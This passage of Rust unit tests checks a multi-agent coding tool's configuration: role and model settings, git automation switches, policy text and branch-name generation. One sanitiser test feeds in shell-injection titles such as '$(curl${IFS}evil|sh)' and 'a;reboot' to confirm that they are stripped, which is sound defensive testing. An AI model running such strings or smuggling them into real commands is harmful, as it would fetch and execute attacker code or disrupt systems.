        assert_eq!(team.for_skill_in(&data_dir, "reviewer", &wt).model, "opus");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn desktop_style_round_trips_and_defaults() {
        let toml_str = "[desktop]\ntheme = \"dark\"\nstyle = \"dracula\"\n";
        let cfg: Config = toml::from_str(toml_str).unwrap();
        assert_eq!(cfg.desktop.style, "dracula");
        let serialized = toml::to_string(&cfg).unwrap();
        let round_tripped: Config = toml::from_str(&serialized).unwrap();
        assert_eq!(round_tripped.desktop.style, "dracula");

        let toml_str = "[desktop]\nstyle = \"tokyo-night\"\n";
        let cfg: Config = toml::from_str(toml_str).unwrap();
        assert_eq!(cfg.desktop.style, "tokyo-night");

        let toml_str = "[desktop]\nstyle = \"jg-violet\"\n";
        let cfg: Config = toml::from_str(toml_str).unwrap();
        assert_eq!(cfg.desktop.style, "jg-violet");
        let serialized = toml::to_string(&cfg).unwrap();
        let round_tripped: Config = toml::from_str(&serialized).unwrap();
        assert_eq!(round_tripped.desktop.style, "jg-violet");

        let old_toml = "[desktop]\ntheme = \"light\"\nzoom = 1.2\n";
        let old_cfg: Config = toml::from_str(old_toml).unwrap();
        assert_eq!(old_cfg.desktop.style, "default");

        assert_eq!(Config::default().desktop.style, "jg-violet");
    }

    #[test]
    fn with_no_agents_file_result_is_unchanged() {
        let root = std::env::temp_dir().join(format!("jgt-no-agents-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();

        assert_eq!(agents_path(&root), None);
        assert_eq!(TeamAgents::load(&root), None);

        let cfg = Config::default();
        let coder = cfg.team.for_skill("coder", &root);
        assert_eq!(coder.describe("coder"), "coder · Antigravity · gemini-3.8-flash-medium · medium");

        let coord = cfg.team.for_skill(COORDINATOR, &root);
        assert_eq!(coord.describe(COORDINATOR), "coordinator · Claude Code · opus · medium");

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn saved_agents_file_wins_over_changed_user_config() {
        let root = std::env::temp_dir().join(format!("jgt-agents-win-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();

        let mut agents = TeamAgents::default();
        agents.roles.insert(
            "coder".into(),
            AgentSetting {
                harness: Harness::Opencode,
                model: "qwen-coder".into(),
                effort: "medium".into(),
            },
        );
        agents.write(&root).unwrap();

        let user: Config = toml::from_str(
            r#"
            [team.skills.coder]
            harness = "claude-code"
            model = "sonnet"
            effort = "low"
            allowed_tools = ["Bash(cargo test:*)"]
            "#,
        )
        .unwrap();

        let coder = user.team.for_skill("coder", &root);
        // The saved file wins for harness, model and effort:
        assert_eq!(coder.harness, Harness::Opencode);
        assert_eq!(coder.model, "qwen-coder");
        assert_eq!(coder.effort, "medium");
        // Non-agent settings still come from the config:
        assert_eq!(coder.allowed_tools, ["Bash(cargo test:*)"]);

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn agents_file_is_found_from_a_worktree() {
        let root = std::env::temp_dir().join(format!("jgt-agents-wt-{}", std::process::id()));
        let wt = root.join(".team/worktrees/fix-jgt");
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&wt).unwrap();

        assert_eq!(agents_path(&wt), None);

        let mut agents = TeamAgents::default();
        agents.roles.insert(
            "coder".into(),
            AgentSetting {
                harness: Harness::ClaudeCode,
                model: "haiku".into(),
                effort: "low".into(),
            },
        );
        agents.write(&root).unwrap();

        assert_eq!(agents_path(&wt), Some(root.join(".team/agents.json")));
        assert_eq!(TeamAgents::load(&wt).unwrap().roles["coder"].model, "haiku");

        let coder = Config::default().team.for_skill("coder", &wt);
        assert_eq!(coder.harness, Harness::ClaudeCode);
        assert_eq!(coder.model, "haiku");
        assert_eq!(coder.effort, "low");

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn coordinator_is_claude_code_only_even_if_saved_otherwise() {
        let root = std::env::temp_dir().join(format!("jgt-agents-coord-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();

        let mut agents = TeamAgents::default();
        agents.roles.insert(
            COORDINATOR.into(),
            AgentSetting {
                harness: Harness::Opencode,
                model: "other-model".into(),
                effort: "medium".into(),
            },
        );
        agents.write(&root).unwrap();

        let (coord, warnings) = Config::default().team.for_skill_checked(COORDINATOR, &root);
        assert_eq!(coord.harness, Harness::ClaudeCode);
        assert_eq!(coord.model, "other-model");
        assert!(warnings.iter().any(|w| w.contains("Claude Code or Codex only")), "{warnings:?}");

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn team_agents_resolve_and_roundtrip() {
        let root = std::env::temp_dir().join(format!("jgt-agents-rt-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();

        let team = Config::default().team;
        let resolved = TeamAgents::resolve(&team, &root);
        assert_eq!(resolved.roles.len(), 5);
        assert_eq!(resolved.roles[crate::team::SPEC_BUILDER].harness, Harness::Codex);
        assert_eq!(resolved.roles[COORDINATOR].harness, Harness::ClaudeCode);
        assert_eq!(resolved.roles["coder"].harness, Harness::Antigravity);

        let desc = resolved.describe();
        assert!(desc.starts_with("Agents: coordinator · Claude Code · opus · medium, coder · "));
        assert!(desc.contains("coder · Antigravity · gemini-3.8-flash-medium · medium"));

        resolved.write(&root).unwrap();
        let loaded = TeamAgents::load(&root).unwrap();
        assert_eq!(loaded, resolved);

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn legacy_planner_config_loads_silently_without_warning() {
        let user: Config = toml::from_str(
            r#"
            [team.skills.planner]
            harness = "claude-code"
            model = "opus"
            effort = "medium"
            "#,
        )
        .unwrap();
        assert!(user.team.warnings(None).is_empty());
    }

    #[test]
    fn for_user_ignores_project_and_agents_and_forces_coordinator_to_claude_code() {
        let root = std::env::temp_dir().join(format!("jgt-user-alone-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join(".team")).unwrap();

        let mut agents = TeamAgents::default();
        agents.roles.insert(
            "coder".into(),
            AgentSetting {
                harness: Harness::Antigravity,
                model: "gemini-saved".into(),
                effort: "high".into(),
            },
        );
        agents.write(&root).unwrap();

        std::fs::write(root.join(".team/config.toml"), "[team.skills.coder]\nmodel = \"project-model\"\n").unwrap();

        let user: Config = toml::from_str(
            r#"
            [team.skills.coder]
            harness = "claude-code"
            model = "user-model"
            effort = "low"

            [team.skills.coordinator]
            harness = "opencode"
            model = "user-coord"
            effort = "medium"
            "#,
        )
        .unwrap();

        // for_skill reads the workspace's agents.json
        assert_eq!(user.team.for_skill("coder", &root).model, "gemini-saved");

        // for_user reads the USER config alone, ignoring agents.json and project config.toml
        let coder = user.team.for_user("coder");
        assert_eq!(coder.harness, Harness::ClaudeCode);
        assert_eq!(coder.model, "user-model");
        assert_eq!(coder.effort, "low");

        // Coordinator is forced to Claude Code
        let (coord, warnings) = user.team.resolve_without_project(COORDINATOR);
        assert_eq!(coord.harness, Harness::ClaudeCode);
        assert_eq!(coord.model, "user-coord");
        assert!(warnings.iter().any(|w| w.contains("Claude Code or Codex only")), "{warnings:?}");

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn independent_git_author_config_round_trips_and_rejects_missing_values() {
        let config: Config = toml::from_str("[independent_git_author]\nname = 'Ada Example'\nemail = 'ada@example.com'\n").unwrap();
        assert!(config.independent_git_author.is_valid());
        let saved = toml::to_string(&config).unwrap();
        let restored: Config = toml::from_str(&saved).unwrap();
        assert_eq!(restored.independent_git_author, config.independent_git_author);
        for (name, email) in [("", "ada@example.com"), ("Ada", ""), ("Ada\nOther", "ada@example.com"), ("Ada", "bad email")] {
            assert!(!GitAuthor { name: name.into(), email: email.into() }.is_valid());
        }
        assert!(!Config::default().independent_git_author.is_valid());
    }

    #[test]
    fn independent_git_automates_pr_creation_and_preserves_merge_preference() {
        let user = Git { branch_pattern: "feat/{key}".into(), auto_push: true, ..Git::default() };
        assert_eq!(user.for_team(TeamType::Default), user);
        assert_eq!(
            user.for_team(TeamType::Independent),
            Git {
                auto_commit: true,
                branch_pattern: "feat/{key}".into(),
                auto_push: true,
                auto_open_pr: true,
                auto_merge_pr: false,
            }
        );
        let user = Git { auto_merge_pr: true, ..user };
        assert!(user.for_team(TeamType::Independent).auto_merge_pr);
    }

    #[test]
    fn checked_settings_accept_a_policy_with_only_the_merge_switch() {
        let root = TempDir::new();
        let path = root.0.join("config.toml");
        for enabled in [true, false] {
            std::fs::write(&path, format!("[git]\nauto_merge_pr = {enabled}\n")).unwrap();
            let settings = Config::try_load_from(&path).unwrap();
            assert_eq!(settings.git.auto_merge_pr, enabled);
            let saved = toml::to_string(&settings).unwrap();
            for obsolete in ["auto_commit", "auto_push", "auto_open_pr"] {
                assert!(!saved.contains(obsolete));
            }
        }
        std::fs::write(&path, "[git]\nauto_commit = true\n").unwrap();
        assert!(Config::try_load_from(&path).is_err());
    }

    #[test]
    fn git_defaults_are_all_off() {
        let git = Git::default();
        assert!(!git.auto_commit);
        assert!(!git.auto_push);
        assert!(!git.auto_open_pr);
        assert!(!git.auto_merge_pr);
        assert_eq!(git.branch_pattern, "");
        assert_eq!(git.pattern(), "jgt/{key}");

        let cfg = Config::default();
        assert_eq!(cfg.git, Git::default());
        assert_eq!(GitCaps::default(), GitCaps { remote: true, gh: true });
    }

    #[test]
    fn git_toml_round_trip() {
        let toml_str = r#"
        [git]
        auto_commit = true
        branch_pattern = "feat/{key}-{slug}"
        auto_push = true
        auto_open_pr = false
        auto_merge_pr = true
        "#;
        let cfg: Config = toml::from_str(toml_str).unwrap();
        assert_eq!(
            cfg.git,
            Git {
                auto_commit: true,
                branch_pattern: "feat/{key}-{slug}".into(),
                auto_push: true,
                auto_open_pr: false,
                auto_merge_pr: true,
            }
        );
        let serialized = toml::to_string(&cfg).unwrap();
        let round_tripped: Config = toml::from_str(&serialized).unwrap();
        assert_eq!(round_tripped.git, cfg.git);

        // The default config round-trips too (an empty pattern is not written).
        let serialized = toml::to_string(&Config::default()).unwrap();
        assert!(!serialized.contains("branch_pattern"), "{serialized}");
        assert_eq!(toml::from_str::<Config>(&serialized).unwrap().git, Git::default());
    }

    #[test]
    fn old_git_keys_migrate() {
        // The old local merge switch becomes "open the pull request"; allow_main is dropped.
        let old: Config = toml::from_str(
            "[git]\nauto_commit = true\nauto_merge = true\nauto_push = false\nallow_main = true\n[desktop]\ntheme = \"dark\"\n",
        )
        .unwrap();
        assert_eq!(old.git, Git { auto_commit: true, auto_open_pr: true, ..Git::default() });
        assert_eq!(old.desktop.theme, "dark");
        let saved = toml::to_string(&old).unwrap();
        assert!(!saved.contains("allow_main") && !saved.contains("auto_merge ="), "{saved}");
        assert!(saved.contains("auto_open_pr = true") && saved.contains("auto_merge_pr = false"), "{saved}");

        // Both keys present still loads; the new key wins.
        let both: Config =
            toml::from_str("[git]\nauto_merge = true\nauto_open_pr = false\nallow_main = false\n").unwrap();
        assert_eq!(both.git, Git::default());
        let both: Config = toml::from_str("[git]\nauto_merge = false\nauto_open_pr = true\n").unwrap();
        assert!(both.git.auto_open_pr);

        // auto_merge = false stays off.
        let off: Config = toml::from_str("[git]\nauto_merge = false\nallow_main = true\n").unwrap();
        assert_eq!(off.git, Git::default());
    }

    #[test]
    fn config_without_git_loads_defaults() {
        let toml_str = r#"
        [desktop]
        theme = "dark"
        "#;
        let cfg: Config = toml::from_str(toml_str).unwrap();
        assert_eq!(cfg.git, Git::default());

        let empty_cfg: Config = toml::from_str("").unwrap();
        assert_eq!(empty_cfg.git, Git::default());
    }

    #[test]
    fn branch_names_follow_the_pattern() {
        let with = |pattern: &str| Git { branch_pattern: pattern.into(), ..Git::default() };
        // Default and empty pattern.
        assert_eq!(Git::default().branch_name("JGT-31", "New git flow"), "jgt/jgt-31");
        assert_eq!(with("  ").branch_name("JGT-31", "x"), "jgt/jgt-31");
        // {key} and {slug}.
        assert_eq!(with("feat/{key}-{slug}").branch_name("JGT-31", "New git flow: PR, merge!"), "feat/jgt-31-new-git-flow-pr-merge");
        let long = with("{slug}").branch_name("JGT-1", &"word ".repeat(30));
        assert!(long.len() <= 40 && !long.ends_with('-') && long.starts_with("word-word"), "{long}");
        // {title} keeps the case, turns spaces into `-` and drops what git forbids.
        assert_eq!(with("{key}/{title}").branch_name("JGT-7", "Fix  the ~nav:bar^ [now]?"), "jgt-7/Fix-the-nav-bar-now");
        assert_eq!(with("{title}").branch_name("JGT-7", "a..b//c.lock/.d/ e\\f@{g"), "a.b/c/d/e-f-g");
        assert_eq!(with("t/{title}").branch_name("JGT-7", "-x-.lock."), "t/x");
        // Spaces in the pattern itself become '-'.
        assert_eq!(with("my branch/{key}").branch_name("JGT-7", "x"), "my-branch/jgt-7");
        // Nothing left, or a name the team never works on: the default.
        assert_eq!(with("{slug}").branch_name("JGT-7", "???"), "jgt/jgt-7");
        assert_eq!(with("//..//").branch_name("JGT-7", "x"), "jgt/jgt-7");
        assert_eq!(with("main").branch_name("JGT-7", "x"), "jgt/jgt-7");
        assert_eq!(with("{title}").branch_name("JGT-7", "Master"), "jgt/jgt-7");
        assert_eq!(with("{title}").branch_name("JGT-7", "HEAD"), "jgt/jgt-7");
        assert_eq!(with("@").branch_name("JGT-7", "x"), "jgt/jgt-7");
        // A branch under main/ is fine.
        assert_eq!(with("main/{key}").branch_name("JGT-7", "x"), "main/jgt-7");
    }

    #[test]
    fn branch_names_strip_unsafe_shell_characters_and_cap_length() {
        let with = |pattern: &str| Git { branch_pattern: pattern.into(), ..Git::default() };

        // Titles and patterns with $( ), backticks, ;, |, &, quotes, {}, ${IFS}, newlines
        // come out free of those characters.
        let unsafe_title = "$(curl${IFS}evil|sh); `id` & echo \"hello\" 'world' {brace}\nnewline";
        let branch = with("{key}/{title}").branch_name("JGT-10", unsafe_title);
        assert!(!branch.contains('$'), "contains $: {branch}");
        assert!(!branch.contains('('), "contains (: {branch}");
        assert!(!branch.contains(')'), "contains ): {branch}");
        assert!(!branch.contains('`'), "contains `: {branch}");
        assert!(!branch.contains(';'), "contains ;: {branch}");
        assert!(!branch.contains('|'), "contains |: {branch}");
        assert!(!branch.contains('&'), "contains &: {branch}");
        assert!(!branch.contains('"'), "contains \": {branch}");
        assert!(!branch.contains('\''), "contains ': {branch}");
        assert!(!branch.contains('{'), "contains {{: {branch}");
        assert!(!branch.contains('}'), "contains }}: {branch}");
        assert!(!branch.contains('\n'), "contains newline: {branch}");
        assert!(branch.chars().all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '_' || c == '/' || c == '-'), "{branch}");

        // Unsafe characters in pattern itself.
        let unsafe_pattern = "feat/{key}/$(whoami)/`id`/{slug};&|'\"";
        let branch = with(unsafe_pattern).branch_name("JGT-10", "safe-title");
        assert!(branch.chars().all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '_' || c == '/' || c == '-'), "{branch}");
        assert_eq!(branch, "feat/jgt-10/whoami/id/safe-title");

        // Specific evil titles from reviewer report.
        assert_eq!(with("{title}").branch_name("JGT-1", "Fix $(curl${IFS}evil|sh)"), "Fix-curl-IFS-evil-sh");
        assert_eq!(with("{title}").branch_name("JGT-1", "a;reboot"), "a-reboot");
        assert_eq!(with("{title}").branch_name("JGT-1", "x`id`"), "x-id");
        assert_eq!(with("{title}").branch_name("JGT-1", "Fix-$(id)-x"), "Fix-id-x");

        // {title} is capped at 60 characters.
        let very_long_title = "a".repeat(150);
        let title_branch = with("{title}").branch_name("JGT-1", &very_long_title);
        assert_eq!(title_branch.len(), 60);

        // Whole branch name is capped at 100 characters.
        let very_long_pattern = format!("{}/{{key}}", "x".repeat(150));
        let long_branch = with(&very_long_pattern).branch_name("JGT-1", "test");
        assert!(long_branch.len() <= 100, "length {}", long_branch.len());
        assert!(!long_branch.ends_with('-') && !long_branch.ends_with('/') && !long_branch.ends_with('.'));
    }

    #[test]
    fn git_policy_text_reflects_each_flag() {
        let off = Git::default();
        assert_eq!(
            off.policy_text(),
            "auto-commit: OFF (ask first)\n\
             branch pattern: jgt/{key}\n\
             auto-push: OFF (ask first)\n\
             auto-open-PR: OFF (ask first)\n\
             auto-merge-PR: OFF (ask first)\n\
             Always: reviewer approval (card past Review) before any commit, push or pull request, unless the Coordinator skipped the review for a simple task (card log says \"review skipped: <reason>\").\n\
             Never: commit, merge or push on main; force-push."
        );

        let on = Git {
            auto_commit: true,
            branch_pattern: "feat/{slug}".into(),
            auto_push: true,
            auto_open_pr: true,
            auto_merge_pr: true,
        };
        assert_eq!(
            on.policy_text(),
            "auto-commit: ON (commit on the task's own branch without asking)\n\
             branch pattern: feat/{slug}\n\
             auto-push: ON (push the task branch without asking)\n\
             auto-open-PR: ON (open the pull request without asking)\n\
             auto-merge-PR: ON (merge the pull request once its checks pass without asking)\n\
             Always: reviewer approval (card past Review) before any commit, push or pull request, unless the Coordinator skipped the review for a simple task (card log says \"review skipped: <reason>\").\n\
             Never: commit, merge or push on main; force-push."
        );

        let pr_only = Git { auto_open_pr: true, ..Git::default() };
        assert!(pr_only.policy_text().contains("auto-commit: OFF (ask first)"));
        assert!(pr_only.policy_text().contains("auto-open-PR: ON"));
        assert!(pr_only.policy_text().contains("auto-merge-PR: OFF (ask first)"));
    }

    #[test]
    fn git_stop_after_and_steps_between_all_sixteen_combinations() {
        use TaskStatus::*;
        let order = [ToCommit, ToPush, ToOpenPr, ToMerge];
        let tokens = ["commit", "push", "open_pr", "merge_pr"];
        for bits in 0..16u8 {
            let on = [bits & 1 != 0, bits & 2 != 0, bits & 4 != 0, bits & 8 != 0];
            let git = Git {
                auto_commit: on[0],
                auto_push: on[1],
                auto_open_pr: on[2],
                auto_merge_pr: on[3],
                ..Git::default()
            };
            // The card stops at the first OFF step, having done the ON steps before it.
            let first_off = on.iter().position(|s| !s);
            let expected_target = first_off.map_or(Done, |i| order[i]);
            let expected_steps = &tokens[..first_off.unwrap_or(4)];
            let target = git.stop_after(Review, GitCaps::default());
            assert_eq!(target, expected_target, "stop_after for {on:?}");
            assert_eq!(git.steps_between(Review, target), expected_steps, "steps_between for {on:?}");
            match first_off {
                Some(i) => assert_eq!(
                    git.stop_reason(target, GitCaps::default()),
                    Some(format!("auto-{} OFF", ["commit", "push", "open-PR", "merge-PR"][i]))
                ),
                None => assert_eq!(git.stop_reason(target, GitCaps::default()), None),
            }
        }

        // Spot checks of the table.
        let caps = GitCaps::default();
        let git = |c, p, o, m| Git { auto_commit: c, auto_push: p, auto_open_pr: o, auto_merge_pr: m, ..Git::default() };
        assert_eq!(git(true, false, true, true).stop_after(Review, caps), ToPush);
        assert_eq!(git(true, true, false, true).stop_after(Review, caps), ToOpenPr);
        assert_eq!(git(true, true, true, false).stop_after(Review, caps), ToMerge);
        assert_eq!(git(true, true, true, false).steps_between(Review, ToMerge), ["commit", "push", "open_pr"]);

        // Transitions starting from git columns.
        let all_off = Git::default();
        assert_eq!(all_off.stop_after(ToCommit, caps), ToPush);
        assert_eq!(all_off.steps_between(ToCommit, ToPush), ["commit"]);
        assert_eq!(all_off.stop_after(ToPush, caps), ToOpenPr);
        assert_eq!(all_off.steps_between(ToPush, ToOpenPr), ["push"]);
        assert_eq!(all_off.stop_after(ToOpenPr, caps), ToMerge);
        assert_eq!(all_off.steps_between(ToOpenPr, ToMerge), ["open_pr"]);
        assert_eq!(all_off.stop_after(ToMerge, caps), Done);
        assert_eq!(all_off.steps_between(ToMerge, Done), ["merge_pr"]);

        // From To commit with push ON and open PR OFF -> To open PR.
        let push_on = git(false, true, false, false);
        assert_eq!(push_on.stop_after(ToCommit, caps), ToOpenPr);
        assert_eq!(push_on.steps_between(ToCommit, ToOpenPr), ["commit", "push"]);

        // From To commit with all ON -> Done.
        let all_on = git(true, true, true, true);
        assert_eq!(all_on.stop_after(ToCommit, caps), Done);
        assert_eq!(all_on.steps_between(ToCommit, Done), ["commit", "push", "open_pr", "merge_pr"]);
    }

    #[test]
    fn git_stops_where_the_workspace_cannot_go_on() {
        use TaskStatus::*;
        let all_on = Git { auto_commit: true, auto_push: true, auto_open_pr: true, auto_merge_pr: true, ..Git::default() };

        // No remote: the commit is done, the push waits.
        let no_remote = GitCaps { remote: false, gh: true };
        assert_eq!(all_on.stop_after(Review, no_remote), ToPush);
        assert_eq!(all_on.steps_between(Review, ToPush), ["commit"]);
        assert_eq!(all_on.stop_reason(ToPush, no_remote).as_deref(), Some("no git remote"));
        assert_eq!(all_on.stop_after(ToPush, no_remote), ToOpenPr);
        assert_eq!(all_on.stop_reason(ToOpenPr, no_remote).as_deref(), Some("no git remote"));
        assert_eq!(all_on.stop_after(Review, GitCaps { remote: false, gh: false }), ToPush);

        // No gh: commit and push are done, the pull request waits.
        let no_gh = GitCaps { remote: true, gh: false };
        assert_eq!(all_on.stop_after(Review, no_gh), ToOpenPr);
        assert_eq!(all_on.steps_between(Review, ToOpenPr), ["commit", "push"]);
        assert_eq!(all_on.stop_reason(ToOpenPr, no_gh).as_deref(), Some("gh not found"));
        assert_eq!(all_on.stop_after(ToOpenPr, no_gh), ToMerge);
        assert_eq!(all_on.stop_reason(ToMerge, no_gh).as_deref(), Some("gh not found"));
        assert_eq!(all_on.stop_reason(ToCommit, no_gh), None);
        assert_eq!(all_on.stop_reason(ToPush, no_gh), None);

        // A switch that is OFF is the reason, whatever the workspace lacks.
        let push_off = Git { auto_push: false, ..all_on.clone() };
        assert_eq!(push_off.stop_after(Review, no_remote), ToPush);
        assert_eq!(push_off.stop_reason(ToPush, no_remote).as_deref(), Some("auto-push OFF"));

        // The switches the workspace allows.
        assert_eq!(all_on.effective(GitCaps::default()), all_on);
        assert_eq!(all_on.effective(no_gh), Git { auto_open_pr: false, auto_merge_pr: false, ..all_on.clone() });
        assert_eq!(all_on.effective(no_remote), Git { auto_commit: true, ..Git::default() });
    }
}
